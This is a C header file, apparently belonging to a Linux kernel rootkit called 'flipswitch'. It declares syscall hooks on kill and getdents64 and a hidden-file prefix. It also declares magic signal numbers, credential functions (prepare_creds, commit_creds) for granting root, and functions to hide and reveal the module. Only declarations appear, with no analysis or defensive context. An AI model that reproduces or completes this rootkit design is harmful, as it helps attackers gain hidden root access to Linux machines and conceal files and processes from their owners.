#ifndef FLIPSWITCH_H
#define FLIPSWITCH_H

#include <linux/init.h>
#include <linux/module.h>
#include <linux/kernel.h>
#include <linux/kprobes.h>
#include <linux/syscalls.h>
#include <linux/version.h>
#include <asm/paravirt.h> 
#include <linux/cred.h>   
#include <linux/sched.h>  
#include <linux/dirent.h> 



extern unsigned long *kill_patch_addr;       
extern int32_t kill_original_offset;         
extern unsigned long *getdents_patch_addr;       
extern int32_t getdents_original_offset;         
extern unsigned long sys_kill_addr;     
extern unsigned long kill_addr;         
extern unsigned long sys_getdents_addr;    
extern unsigned long getdents_addr;         

#define DUMP_SIZE 0x5000
#define MAGIC_SIG 64
#define HIDDEN_PREFIX "flipswitch"
#define MAGIC_SIG_SHOW 63


typedef unsigned long (*kallsyms_lookup_name_t)(const char *name);
extern kallsyms_lookup_name_t kallsyms_lookup_name_ref;
extern struct cred *(*prepare_creds_ptr)(void);
extern void (*commit_creds_ptr)(struct cred *);


int install_patch(void);

void remove_patch(void);

void show_module(void);

asmlinkage long hook_kill(const struct pt_regs *regs);
asmlinkage long hook_getdents64(const struct pt_regs *regs);



#endif

